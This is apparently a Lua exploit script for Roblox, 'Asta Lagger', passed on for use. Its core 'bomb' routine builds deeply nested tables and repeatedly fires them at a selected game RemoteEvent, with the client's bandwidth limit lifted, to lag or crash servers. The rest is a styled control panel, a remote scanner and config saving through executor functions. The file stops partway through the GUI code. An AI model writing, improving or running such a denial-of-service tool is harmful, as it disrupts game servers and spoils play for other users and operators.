-- Asta Lagger
-- Unified lagger combining best features from all sources
-- Cleaned & rebuilt by Asta

repeat task.wait() until game:IsLoaded()

local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local CoreGui = game:GetService("CoreGui")
local NetworkClient = game:GetService("NetworkClient")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

-- ==================== CONFIGURATION ====================
local isMobile = UserInputService.TouchEnabled and not UserInputService.MouseEnabled

local CONFIG = {
    Names = {
        ScreenGui = "Asta_Lagger",
        ConfigFile = "Asta_Lagger_Config.json"
    },

    Lagger = isMobile and {
        TableIncrease = 290,
        Tries = 1,
        LoopWaitTime = 0.85
    } or {
        TableIncrease = 265,
        Tries = 1,
        LoopWaitTime = 0.05
    },

    Keybind = Enum.KeyCode.F,
    GuiHideKey = Enum.KeyCode.LeftControl,

    Colors = {
        bg = Color3.fromRGB(20, 0, 30),
        card = Color3.fromRGB(30, 0, 40),
        cardActive = Color3.fromRGB(50, 0, 70),
        border = Color3.fromRGB(60, 0, 100),
        borderActive = Color3.fromRGB(150, 0, 255),
        text = Color3.fromRGB(255, 255, 255),
        textSub = Color3.fromRGB(200, 150, 255),
        accent = Color3.fromRGB(150, 0, 255),
        accentDark = Color3.fromRGB(80, 0, 150),
        pillOff = Color3.fromRGB(30, 0, 40),
        dotOff = Color3.fromRGB(60, 0, 80),
        button = Color3.fromRGB(80, 0, 120),
        buttonHover = Color3.fromRGB(120, 0, 180)
    },

    CustomRemotePath = "RobloxReplicatedStorage.SetPlayerBlockList"
}

-- ==================== STATE ====================
local State = {
    laggerEnabled = false,
    laggerThread = nil,
    guiVisible = true,
    minimized = false,
    listeningForKey = false,
    selectedRemotePath = CONFIG.CustomRemotePath
}

local UI = {}

-- ==================== UTILITY FUNCTIONS ====================
local function getPurpleSequence()
    return ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromRGB(150, 0, 255)),
        ColorSequenceKeypoint.new(0.5, Color3.fromRGB(80, 0, 150)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(150, 0, 255))
    })
end

local function makeDraggable(gui)
    local dragging, dragInput, dragStart, startPos

    gui.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            dragStart = input.Position
            startPos = gui.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then
                    dragging = false
                end
            end)
        end
    end)

    gui.InputChanged:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
            dragInput = input
        end
    end)

    UserInputService.InputChanged:Connect(function(input)
        if input == dragInput and dragging then
            local delta = input.Position - dragStart
            gui.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
end

-- ==================== CONFIG SYSTEM ====================
local function saveConfig()
    if writefile then
        local data = {
            Keybind = CONFIG.Keybind.Name,
            TableIncrease = CONFIG.Lagger.TableIncrease,
            Tries = CONFIG.Lagger.Tries,
            LoopWaitTime = CONFIG.Lagger.LoopWaitTime,
            RemotePath = State.selectedRemotePath
        }
        pcall(function() writefile(CONFIG.Names.ConfigFile, HttpService:JSONEncode(data)) end)
    end
end

local function loadConfig()
    if isfile and isfile(CONFIG.Names.ConfigFile) and readfile then
        local success, data = pcall(function()
            return HttpService:JSONDecode(readfile(CONFIG.Names.ConfigFile))
        end)

        if success and data then
            if data.Keybind and Enum.KeyCode[data.Keybind] then
                CONFIG.Keybind = Enum.KeyCode[data.Keybind]
            end
            if data.TableIncrease then CONFIG.Lagger.TableIncrease = data.TableIncrease end
            if data.Tries then CONFIG.Lagger.Tries = data.Tries end
            if data.LoopWaitTime then CONFIG.Lagger.LoopWaitTime = data.LoopWaitTime end
            if data.RemotePath then State.selectedRemotePath = data.RemotePath end
        end
    end
end

local function deleteConfig()
    if isfile and isfile(CONFIG.Names.ConfigFile) and delfile then
        pcall(function() delfile(CONFIG.Names.ConfigFile) end)
    end
end

-- ==================== REMOTE SCANNER ====================
local remotesList = {}

local function scanRemotes()
    remotesList = {}
    local function recurse(obj, currentPath)
        for _, child in ipairs(obj:GetChildren()) do
            local newPath = currentPath == "" and child.Name or currentPath .. "." .. child.Name
            if child:IsA("RemoteEvent") or child:IsA("RemoteFunction") or child:IsA("UnreliableRemoteEvent") then
                table.insert(remotesList, {path = newPath, obj = child})
            end
            recurse(child, newPath)
        end
    end
    recurse(game, "")
    table.sort(remotesList, function(a, b) return a.path < b.path end)
end

local function resolveRemote(path)
    if not path or path == "" then return nil end
    local obj = game
    local cleaned = path:gsub("^game%.", "")
    for segment in cleaned:gmatch("[^%.]+") do
        if obj then obj = obj[segment] else return nil end
    end
    return obj
end

-- ==================== CORE LAGGER LOGIC (KEEP SAME) ====================
local function getmaxvalue(val)
    local mainvalueifonetable = 499999
    if type(val) ~= "number" then return nil end
    return mainvalueifonetable / (val + 2)
end

local function bomb(tableincrease, tries)
    local maintable = {}
    local spammedtable = {}
    table.insert(spammedtable, {})
    local z = spammedtable[1]
    for i = 1, tableincrease do
        local tableins = {}
        table.insert(z, tableins)
        z = tableins
    end
    local maximum = getmaxvalue(tableincrease) or 9999999
    for i = 1, maximum do
        table.insert(maintable, spammedtable)
        if i % 5000 == 0 then task.wait() end
    end

    local remote = resolveRemote(State.selectedRemotePath)
    if remote then
        for i = 1, tries do
            pcall(function()
                if remote:IsA("RemoteEvent") or remote:IsA("UnreliableRemoteEvent") then
                    remote:FireServer(maintable)
                elseif remote:IsA("RemoteFunction") then
                    remote:InvokeServer(maintable)
                end
            end)
        end
    end
end

local function startLaggerLoop()
    while State.laggerEnabled do
        pcall(function() NetworkClient:SetOutgoingKBPSLimit(math.huge) end)
        task.spawn(function()
            bomb(CONFIG.Lagger.TableIncrease, CONFIG.Lagger.Tries)
        end)
        task.wait(math.max(CONFIG.Lagger.LoopWaitTime, 0.15))
    end
end

local function stopLagger()
    State.laggerEnabled = false
    if State.laggerThread then
        pcall(function() coroutine.close(State.laggerThread) end)
        State.laggerThread = nil
    end
    pcall(function() NetworkClient:SetOutgoingKBPSLimit(0) end)
end

local function startLagger()
    if State.laggerThread then return end
    State.laggerEnabled = true
    State.laggerThread = coroutine.create(startLaggerLoop)
    coroutine.resume(State.laggerThread)
end

local function setLaggerState(state)
    State.laggerEnabled = state
    if state then
        startLagger()
    else
        stopLagger()
    end
end

-- ==================== LOADING SCREEN ====================
local function runLoadingScreen(onComplete)
    task.spawn(function()
        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "Asta_Loading"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.DisplayOrder = 999999
        screenGui.Parent = PlayerGui

        local bg = Instance.new("Frame")
        bg.Size = UDim2.new(1, 0, 1, 0)
        bg.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
        bg.BorderSizePixel = 0
        bg.BackgroundTransparency = 1
        bg.Parent = screenGui

        local titleText = Instance.new("TextLabel")
        titleText.Size = UDim2.new(1, 0, 0.3, 0)
        titleText.Position = UDim2.new(0, 0, 0.25, 0)
        titleText.BackgroundTransparency = 1
        titleText.Text = "Asta Lagger"
        titleText.TextColor3 = Color3.fromRGB(150, 0, 255)
        titleText.TextScaled = true
        titleText.Font = Enum.Font.GothamBlack
        titleText.TextTransparency = 1
        titleText.Parent = bg

        local subText = Instance.new("TextLabel")
        subText.Size = UDim2.new(1, 0, 0.15, 0)
        subText.Position = UDim2.new(0, 0, 0.55, 0)
        subText.BackgroundTransparency = 1
        subText.Text = "Lagger"
        subText.TextColor3 = Color3.fromRGB(200, 150, 255)
        subText.TextScaled = true
        subText.Font = Enum.Font.GothamBold
        subText.TextTransparency = 1
        subText.Parent = bg

        local skipBtn = Instance.new("TextButton")
        skipBtn.Size = UDim2.new(0, 140, 0, 40)
        skipBtn.Position = UDim2.new(0.5, -70, 0.78, 0)
        skipBtn.BackgroundColor3 = Color3.fromRGB(80, 0, 120)
        skipBtn.Text = "Skip"
        skipBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
        skipBtn.TextSize = 16
        skipBtn.Font = Enum.Font.GothamBold
        skipBtn.BorderSizePixel = 0
        skipBtn.BackgroundTransparency = 1
        skipBtn.TextTransparency = 1
        skipBtn.AutoButtonColor = false
        skipBtn.Parent = bg
        Instance.new("UICorner", skipBtn).CornerRadius = UDim.new(0, 8)

        local stroke = Instance.new("UIStroke", skipBtn)
        stroke.Color = Color3.fromRGB(150, 0, 255)
        stroke.Thickness = 2
        stroke.Transparency = 1

        local fadeIn = TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
        local fadeOut = TweenInfo.new(0.6, Enum.EasingStyle.Quad, Enum.EasingDirection.In)

        TweenService:Create(bg, fadeIn, {BackgroundTransparency = 0}):Play()
        task.wait(0.4)
        TweenService:Create(titleText, fadeIn, {TextTransparency = 0}):Play()
        task.wait(0.3)
        TweenService:Create(subText, fadeIn, {TextTransparency = 0}):Play()
        task.wait(0.5)
        TweenService:Create(skipBtn, fadeIn, {BackgroundTransparency = 0, TextTransparency = 0}):Play()
        TweenService:Create(stroke, fadeIn, {Transparency = 0}):Play()

        local hasSkipped = false
        local function skip()
            if hasSkipped then return end
            hasSkipped = true
            TweenService:Create(bg, fadeOut, {BackgroundTransparency = 1}):Play()
            TweenService:Create(titleText, fadeOut, {TextTransparency = 1}):Play()
            TweenService:Create(subText, fadeOut, {TextTransparency = 1}):Play()
            TweenService:Create(skipBtn, fadeOut, {BackgroundTransparency = 1, TextTransparency = 1}):Play()
            TweenService:Create(stroke, fadeOut, {Transparency = 1}):Play()
            task.wait(1)
            screenGui:Destroy()
            if onComplete then onComplete() end
        end

        skipBtn.MouseButton1Click:Connect(skip)
        UserInputService.InputBegan:Connect(function(input, gameProcessed)
            if gameProcessed then return end
            if input.KeyCode == Enum.KeyCode.Escape or input.UserInputType == Enum.UserInputType.MouseButton2 then
                skip()
            end
        end)

        task.wait(4)
        skip()
    end)
end

-- ==================== MAIN GUI CREATION ====================
local function createMainGUI()
    -- Cleanup existing
    for _, v in pairs(CoreGui:GetChildren()) do
        if v.Name == CONFIG.Names.ScreenGui then v:Destroy() end
    end
    for _, v in pairs(PlayerGui:GetChildren()) do
        if v.Name == CONFIG.Names.ScreenGui then v:Destroy() end
    end

    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = CONFIG.Names.ScreenGui
    screenGui.ResetOnSpawn = false
    screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    screenGui.DisplayOrder = 999
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(screenGui) end end)
    pcall(function() screenGui.Parent = CoreGui end)
    if not screenGui.Parent then screenGui.Parent = PlayerGui end

    -- Main Frame
    local mainFrame = Instance.new("Frame")
    mainFrame.Name = "MainFrame"
    mainFrame.Size = UDim2.new(0, 280, 0, 340)
    mainFrame.Position = UDim2.new(0.5, -140, 0.5, -170)
    mainFrame.BackgroundColor3 = CONFIG.Colors.bg
    mainFrame.BackgroundTransparency = 0.1
    mainFrame.BorderSizePixel = 0
    mainFrame.Active = true
    mainFrame.ClipsDescendants = true
    mainFrame.Parent = screenGui
    makeDraggable(mainFrame)

    local mainCorner = Instance.new("UICorner", mainFrame)
    mainCorner.CornerRadius = UDim.new(0, 12)

    local mainStroke = Instance.new("UIStroke", mainFrame)
    mainStroke.Color = CONFIG.Colors.border
    mainStroke.Thickness = 2
    mainStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

    local mainGrad = Instance.new("UIGradient", mainStroke)
    mainGrad.Color = getPurpleSequence()
    mainGrad.Rotation = 45

    task.spawn(function()
        while mainFrame and mainFrame.Parent do
            mainGrad.Rotation = (mainGrad.Rotation + 1.5) % 360
            task.wait()
        end
    end)

    -- Title Bar
    local titleBar = Instance.new("Frame")
    titleBar.Size = UDim2.new(1, 0, 0, 36)
    titleBar.BackgroundTransparency = 1
    titleBar.Parent = mainFrame

    local titleLabel = Instance.new("TextLabel")
    titleLabel.Size = UDim2.new(1, -80, 1, 0)
    titleLabel.Position = UDim2.new(0, 12, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Text = "Asta Lagger"
    titleLabel.TextColor3 = CONFIG.Colors.accent
    titleLabel.TextSize = 14
    titleLabel.Font = Enum.Font.GothamBlack
    titleLabel.TextXAlignment = Enum.TextXAlignment.Left
    titleLabel.Parent = titleBar

    local titleGrad = Instance.new("UIGradient", titleLabel)
    titleGrad.Color = getPurpleSequence()

    task.spawn(function()
        while titleLabel and titleLabel.Parent do
            titleGrad.Rotation = (titleGrad.Rotation + 2) % 360
            task.wait()
        end
    end)

    -- Minimize Button
    local minBtn = Instance.new("TextButton")
    minBtn.Size = UDim2.new(0, 28, 0, 28)
    minBtn.Position = UDim2.new(1, -36, 0, 4)
    minBtn.BackgroundColor3 = CONFIG.Colors.card
    minBtn.Text = "-"
    minBtn.TextColor3 = CONFIG.Colors.accent
    minBtn.Font = Enum.Font.GothamBlack
    minBtn.TextSize = 16
    minBtn.AutoButtonColor = false
    minBtn.Parent = titleBar
    Instance.new("UICorner", minBtn).CornerRadius = UDim.new(0, 6)

    local minStroke = Instance.new("UIStroke", minBtn)
    minStroke.Color = CONFIG.Colors.border
    minStroke.Thickness = 1

    -- Divider
    local divider = Instance.new("Frame")
    divider.Size = UDim2.new(1, -20, 0, 1)
    divider.Position = UDim2.new(0, 10, 0, 36)
    divider.BackgroundColor3 = CONFIG.Colors.border
    divider.BackgroundTransparency = 0.3
    divider.BorderSizePixel = 0
    divider.Parent = mainFrame

    -- ==================== TOGGLE ROW ====================
    local toggleRow = Instance.new("Frame")
    toggleRow.Size = UDim2.new(1, -20, 0, 44)
    toggleRow.Position = UDim2.new(0, 10, 0, 46)
    toggleRow.BackgroundColor3 = CONFIG.Colors.card
    toggleRow.BorderSizePixel = 0
    toggleRow.Parent = mainFrame
    Instance.new("UICorner", toggleRow).CornerRadius = UDim.new(0, 8)

    local toggleStroke = Instance.new("UIStroke", toggleRow)
    toggleStroke.Color = CONFIG.Colors.border
    toggleStroke.Thickness = 1

    local toggleGrad = Instance.new("UIGradient", toggleStroke)
    toggleGrad.Color = getPurpleSequence()

    task.spawn(function()
        while toggleRow and toggleRow.Parent do
            toggleGrad.Rotation = (toggleGrad.Rotation + 1) % 360
            task.wait()
        end
    end)

    local toggleLabel = Instance.new("TextLabel")
    toggleLabel.Size = UDim2.new(1, -100, 1, 0)
    toggleLabel.Position = UDim2.new(0, 14, 0, 0)
    toggleLabel.BackgroundTransparency = 1
    toggleLabel.Text = "Enable Lagger"
    toggleLabel.TextColor3 = CONFIG.Colors.text
    toggleLabel.Font = Enum.Font.GothamBold
    toggleLabel.TextSize = 13
    toggleLabel.TextXAlignment = Enum.TextXAlignment.Left
    toggleLabel.Parent = toggleRow

    local statusLabel = Instance.new("TextLabel")
    statusLabel.Size = UDim2.new(1, -100, 0, 16)
    statusLabel.Position = UDim2.new(0, 14, 0, 26)
    statusLabel.BackgroundTransparency = 1
    statusLabel.Text = "STATUS: SLEEPING"
    statusLabel.TextColor3 = CONFIG.Colors.textSub
    statusLabel.Font = Enum.Font.GothamSemibold
    statusLabel.TextSize = 10
    statusLabel.TextXAlignment = Enum.TextXAlignment.Left
    statusLabel.Parent = toggleRow

    -- Pill Toggle
    local pillBg = Instance.new("Frame")
    pillBg.Size = UDim2.new(0, 44, 0, 22)
    pillBg.Position = UDim2.new(1, -54, 0.5, -11)
    pillBg.BackgroundColor3 = CONFIG.Colors.pillOff
    pillBg.BorderSizePixel = 0
    pillBg.Parent = toggleRow
    Instance.new("UICorner", pillBg).CornerRadius = UDim.new(1, 0)

    local pillStroke = Instance.new("UIStroke", pillBg)
    pillStroke.Color = CONFIG.Colors.border
    pillStroke.Thickness = 1

    local dot = Instance.new("Frame")
    dot.Size = UDim2.new(0, 16, 0, 16)
    dot.Position = UDim2.new(0, 3, 0.5, -8)
    dot.BackgroundColor3 = CONFIG.Colors.dotOff
    dot.BorderSizePixel = 0
    dot.Parent = pillBg
    Instance.new("UICorner", dot).CornerRadius = UDim.new(1, 0)

    local pillHit = Instance.new("TextButton")
    pillHit.Size = UDim2.new(1, 0, 1, 0)
    pillHit.BackgroundTransparency = 1
    pillHit.Text = ""
    pillHit.Parent = pillBg

    local rowHit = Instance.new("TextButton")
    rowHit.Size = UDim2.new(1, 0, 1, 0)
    rowHit.BackgroundTransparency = 1
    rowHit.Text = ""
    rowHit.Parent = toggleRow

    -- ==================== REMOTE SELECTOR ====================
    local remoteLabel = Instance.new("TextLabel")
    remoteLabel.Size = UDim2.new(0, 60, 0, 22)
    remoteLabel.Position = UDim2.new(0, 10, 0, 96)
    remoteLabel.BackgroundTransparency = 1
    remoteLabel.Text = "Remote:"
    remoteLabel.TextColor3 = CONFIG.Colors.textSub
    remoteLabel.Font = Enum.Font.Gotham
    remoteLabel.TextSize = 11
    remoteLabel.TextXAlignment = Enum.TextXAlignment.Left
    remoteLabel.Parent = mainFrame

    local currentRemoteBtn = Instance.new("TextButton")
    currentRemoteBtn.Size = UDim2.new(1, -80, 0, 24)
    currentRemoteBtn.Position = UDim2.new(0, 75, 0, 95)
    currentRemoteBtn.BackgroundColor3 = CONFIG.Colors.card
    currentRemoteBtn.Text = State.selectedRemotePath
    currentRemoteBtn.TextColor3 = CONFIG.Colors.text
    currentRemoteBtn.TextSize = 9
    currentRemoteBtn.Font = Enum.Font.GothamBold
    currentRemoteBtn.BorderSizePixel = 0
    currentRemoteBtn.TextXAlignment = Enum.TextXAlignment.Left
    currentRemoteBtn.TextTruncate = Enum.TextTruncate.AtEnd
    currentRemoteBtn.AutoButtonColor = false
    currentRemoteBtn.Parent = mainFrame
    Instance.new("UICorner", currentRemoteBtn).CornerRadius = UDim.new(0, 6)

    local crStroke = Instance.new("UIStroke", currentRemoteBtn)
    crStroke.Color = CONFIG.Colors.border
    crStroke.Thickness = 1

    local remoteSelector = Instance.new("Frame")
    remoteSelector.Name = "RemoteSelector"
    remoteSelector.Size = UDim2.new(1, -20, 0, 160)
    remoteSelector.Position = UDim2.new(0, 10, 0, 280)
    remoteSelector.BackgroundColor3 = CONFIG.Colors.card
    remoteSelector.BorderSizePixel = 0
    remoteSelector.Visible = false
    remoteSelector.Parent = mainFrame
    Instance.new("UICorner", remoteSelector).CornerRadius = UDim.new(0, 10)

    local rsStroke = Instance.new("UIStroke", remoteSelector)
    rsStroke.Color = CONFIG.Colors.border
    rsStroke.Thickness = 1

    local rsGrad = Instance.new("UIGradient", rsStroke)
    rsGrad.Color = getPurpleSequence()

    task.spawn(function()
        while remoteSelector and remoteSelector.Parent do
            rsGrad.Rotation = (rsGrad.Rotation + 1) % 360
            task.wait()
        end
    end)

    local selectorTitle = Instance.new("TextLabel")
    selectorTitle.Size = UDim2.new(1, 0, 0, 25)
    selectorTitle.BackgroundTransparency = 1
    selectorTitle.Text = "Select Remote"
    selectorTitle.TextColor3 = CONFIG.Colors.accent
    selectorTitle.Font = Enum.Font.GothamBold
    selectorTitle.TextSize = 12
    selectorTitle.Parent = remoteSelector

    local remoteScroll = Instance.new("ScrollingFrame")
    remoteScroll.Size = UDim2.new(1, -10, 1, -35)
    remoteScroll.Position = UDim2.new(0, 5, 0, 30)
    remoteScroll.BackgroundTransparency = 1
    remoteScroll.ScrollBarThickness = 4
    remoteScroll.ScrollBarImageColor3 = CONFIG.Colors.accent
    remoteScroll.Parent = remoteSelector

    local scrollLayout = Instance.new("UIListLayout", remoteScroll)
    scrollLayout.SortOrder = Enum.SortOrder.LayoutOrder
    scrollLayout.Padding = UDim.new(0, 2)

    scrollLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
        remoteScroll.CanvasSize = UDim2.new(0, 0, 0, scrollLayout.AbsoluteContentSize.Y + 10)
    end)

    local function populateRemoteList()
        for _, child in ipairs(remoteScroll:GetChildren()) do
            if child:IsA("TextButton") then child:Destroy() end
        end

        scanRemotes()
        for i, remoteData in ipairs(remotesList) do
            local btn = Instance.new("TextButton")
            btn.Size = UDim2.new(1, 0, 0, 24)
            btn.BackgroundColor3 = CONFIG.Colors.bg
            btn.Text = remoteData.path
            btn.TextColor3 = CONFIG.Colors.text
            btn.TextSize = 9
            btn.Font = Enum.Font.Gotham
            btn.TextXAlignment = Enum.TextXAlignment.Left
            btn.LayoutOrder = i
            btn.AutoButtonColor = false
            btn.Parent = remoteScroll
            Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 4)

            btn.MouseEnter:Connect(function()
                TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundColor3 = CONFIG.Colors.cardActive}):Play()
            end)
            btn.MouseLeave:Connect(function()
                TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundColor3 = CONFIG.Colors.bg}):Play()
            end)

            btn.MouseButton1Click:Connect(function()
                State.selectedRemotePath = remoteData.path
                currentRemoteBtn.Text = remoteData.path
                remoteSelector.Visible = false
                TweenService:Create(mainFrame, TweenInfo.new(0.25), {Size = State.minimized and UDim2.new(0, 280, 0, 40) or UDim2.new(0, 280, 0, 340)}):Play()
                saveConfig()
            end)
        end
    end

    currentRemoteBtn.MouseButton1Click:Connect(function()
        if remoteSelector.Visible then
            remoteSelector.Visible = false
            TweenService:Create(mainFrame, TweenInfo.new(0.25), {Size = UDim2.new(0, 280, 0, 340)}):Play()
        else
            populateRemoteList()
            remoteSelector.Visible = true
            TweenService:Create(mainFrame, TweenInfo.new(0.25), {Size = UDim2.new(0, 280, 0, 500)}):Play()
        end
    end)

    -- ==================== SETTINGS FRAME ====================
    local settingsFrame = Instance.new("Frame")
    settingsFrame.Size = UDim2.new(1, -20, 0, 130)
    settingsFrame.Position = UDim2.new(0, 10, 0, 125)
    settingsFrame.BackgroundColor3 = CONFIG.Colors.card
    settingsFrame.BorderSizePixel = 0
    settingsFrame.Parent = mainFrame
    Instance.new("UICorner", settingsFrame).CornerRadius = UDim.new(0, 10)

    local sfStroke = Instance.new("UIStroke", settingsFrame)
    sfStroke.Color = CONFIG.Colors.border
    sfStroke.Thickness = 1

    local sfGrad = Instance.new("UIGradient", sfStroke)
    sfGrad.Color = getPurpleSequence()

    task.spawn(function()
        while settingsFrame and settingsFrame.Parent do
            sfGrad.Rotation = (sfGrad.Rotation + 1) % 360
            task.wait()
        end
    end)

    local function createSettingRow(parent, yOffset, labelText, initialValue, step, isDecimal, configKey)
        local row = Instance.new("Frame")
        row.Size = UDim2.new(1, 0, 0, 36)
        row.Position = UDim2.new(0, 0, 0, yOffset)
        row.BackgroundTransparency = 1
        row.Parent = parent

        local lbl = Instance.new("TextLabel")
        lbl.Size = UDim2.new(0.35, 0, 1, 0)
        lbl.Position = UDim2.new(0, 10, 0, 0)
        lbl.BackgroundTransparency = 1
        lbl.Text = labelText
        lbl.TextColor3 = CONFIG.Colors.textSub
        lbl.Font = Enum.Font.Gotham
        lbl.TextSize = 11
        lbl.TextXAlignment = Enum.TextXAlignment.Left
        lbl.Parent = row

        local valueBox = Instance.new("TextBox")
        valueBox.Size = UDim2.new(0, 70, 0, 26)
        valueBox.Position = UDim2.new(0.38, 0, 0.5, -13)
        valueBox.BackgroundColor3 = CONFIG.Colors.bg
        valueBox.Text = isDecimal and string.format("%.2f", initialValue) or tostring(math.floor(initialValue))
        valueBox.TextColor3 = CONFIG.Colors.text
        valueBox.TextSize = 11
        valueBox.Font = Enum.Font.GothamBold
        valueBox.BorderSizePixel = 0
        valueBox.ClearTextOnFocus = false
        valueBox.Parent = row
        Instance.new("UICorner", valueBox).CornerRadius = UDim.new(0, 4)

        local vbStroke = Instance.new("UIStroke", valueBox)
        vbStroke.Color = CONFIG.Colors.border
        vbStroke.Thickness = 1

        local minusBtn = Instance.new("TextButton")
        minusBtn.Size = UDim2.new(0, 28, 0, 26)
        minusBtn.Position = UDim2.new(0.72, 0, 0.5, -13)
        minusBtn.BackgroundColor3 = CONFIG.Colors.cardActive
        minusBtn.Text = "-"
        minusBtn.TextColor3 = Color3.fromRGB(255, 100, 100)
        minusBtn.Font = Enum.Font.GothamBold
        minusBtn.TextSize = 16
        minusBtn.AutoButtonColor = false
        minusBtn.Parent = row
        Instance.new("UICorner", minusBtn).CornerRadius = UDim.new(0, 4)

        local plusBtn = Instance.new("TextButton")
        plusBtn.Size = UDim2.new(0, 28, 0, 26)
        plusBtn.Position = UDim2.new(0.82, 0, 0.5, -13)
        plusBtn.BackgroundColor3 = CONFIG.Colors.cardActive
        plusBtn.Text = "+"
        plusBtn.TextColor3 = Color3.fromRGB(100, 255, 100)
        plusBtn.Font = Enum.Font.GothamBold
        plusBtn.TextSize = 16
        plusBtn.AutoButtonColor = false
        plusBtn.Parent = row
        Instance.new("UICorner", plusBtn).CornerRadius = UDim.new(0, 4)

        local currentVal = initialValue

        local function updateValue(newVal)
            currentVal = newVal
            valueBox.Text = isDecimal and string.format("%.2f", currentVal) or tostring(math.floor(currentVal))
            CONFIG.Lagger[configKey] = currentVal
            saveConfig()
        end

        valueBox.FocusLost:Connect(function()
            local num = tonumber(valueBox.Text)
            if num then
                if isDecimal then
                    num = math.clamp(num, 0.01, 2)
                else
                    num = math.clamp(math.floor(num), 1, 500)
                end
                updateValue(num)
            else
                updateValue(currentVal)
            end
        end)

        minusBtn.MouseButton1Click:Connect(function()
            local newVal = currentVal - step
            if isDecimal then newVal = math.max(0.01, newVal) else newVal = math.max(1, newVal) end
            updateValue(newVal)
        end)

        plusBtn.MouseButton1Click:Connect(function()
            local newVal = currentVal + step
            if isDecimal then newVal = math.min(2, newVal) else newVal = math.min(500, newVal) end
            updateValue(newVal)
        end)
    end

    createSettingRow(settingsFrame, 8, "Table Increase", CONFIG.Lagger.TableIncrease, 10, false, "TableIncrease")
    createSettingRow(settingsFrame, 48, "Tries", CONFIG.Lagger.Tries, 1, false, "Tries")
    createSettingRow(settingsFrame, 88, "Loop Delay", CONFIG.Lagger.LoopWaitTime, 0.01, true, "LoopWaitTime")

    -- ==================== KEYBIND ROW ====================
    local keybindRow = Instance.new("Frame")
    keybindRow.Size = UDim2.new(1, -20, 0, 36)
    keybindRow.Position = UDim2.new(0, 10, 0, 262)
    keybindRow.BackgroundColor3 = CONFIG.Colors.card
    keybindRow.BorderSizePixel = 0
    keybindRow.Parent = mainFrame
    Instance.new("UICorner", keybindRow).CornerRadius = UDim.new(0, 8)

    local kbStroke = Instance.new("UIStroke", keybindRow)
    kbStroke.Color = CONFIG.Colors.border
    kbStroke.Thickness = 1

    local kbGrad = Instance.new("UIGradient", kbStroke)
    kbGrad.Color = getPurpleSequence()

    task.spawn(function()
        while keybindRow and keybindRow.Parent do
            kbGrad.Rotation = (kbGrad.Rotation + 1) % 360
            task.wait()
        end
    end)

    local keybindLabel = Instance.new("TextLabel")
    keybindLabel.Size = UDim2.new(0.5, 0, 1, 0)
    keybindLabel.Position = UDim2.new(0, 12, 0, 0)
    keybindLabel.BackgroundTransparency = 1
    keybindLabel.Text = "Keybind"
    keybindLabel.TextColor3 = CONFIG.Colors.textSub
    keybindLabel.Font = Enum.Font.Gotham
    keybindLabel.TextSize = 12
    keybindLabel.TextXAlignment = Enum.TextXAlignment.Left
    keybindLabel.Parent = keybindRow

    local keybindBtn = Instance.new("TextButton")
    keybindBtn.Size = UDim2.new(0, 70, 0, 24)
    keybindBtn.Position = UDim2.new(1, -82, 0.5, -12)
    keybindBtn.BackgroundColor3 = CONFIG.Colors.bg
    keybindBtn.Text = "[ " .. CONFIG.Keybind.Name:sub(1, 3) .. " ]"
    keybindBtn.TextColor3 = CONFIG.Colors.accent
    keybindBtn.Font = Enum.Font.GothamBold
    keybindBtn.TextSize = 11
    keybindBtn.AutoButtonColor = false
    keybindBtn.Parent = keybindRow
    Instance.new("UICorner", keybindBtn).CornerRadius = UDim.new(0, 5)

    local kbBtnStroke = Instance.new("UIStroke", keybindBtn)
    kbBtnStroke.Color = CONFIG.Colors.border
    kbBtnStroke.Thickness = 1

    -- ==================== CONFIG BUTTONS ====================
    local configFrame = Instance.new("Frame")
    configFrame.Size = UDim2.new(1, -20, 0, 28)
    configFrame.Position = UDim2.new(0, 10, 0, 304)
    configFrame.BackgroundTransparency = 1
    configFrame.Parent = mainFrame

    local function createConfigBtn(text, pos, color, func)
        local btn = Instance.new("TextButton")
        btn.Size = UDim2.new(0.31, 0, 1, 0)
        btn.Position = pos
        btn.BackgroundColor3 = color
        btn.Text = text
        btn.TextColor3 = CONFIG.Colors.text
        btn.Font = Enum.Font.GothamBold
        btn.TextSize = 9
        btn.AutoButtonColor = false
        btn.Parent = configFrame
        Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 6)

        btn.MouseEnter:Connect(function()
            TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundColor3 = CONFIG.Colors.buttonHover}):Play()
        end)
        btn.MouseLeave:Connect(function()
            TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundColor3 = color}):Play()
        end)

        btn.MouseButton1Click:Connect(func)
        return btn
    end

    createConfigBtn("Save", UDim2.new(0, 0, 0, 0), CONFIG.Colors.button, saveConfig)
    createConfigBtn("Load", UDim2.new(0.345, 0, 0, 0), Color3.fromRGB(80, 0, 120), loadConfig)
    createConfigBtn("Delete", UDim2.new(0.69, 0, 0, 0), Color3.fromRGB(80, 30, 30), deleteConfig)

    -- ==================== FLOATING BUTTON ====================
    local floatingBtn = Instance.new("TextButton")
    floatingBtn.Name = "FloatingButton"
    floatingBtn.Size = UDim2.new(0, 70, 0, 70)
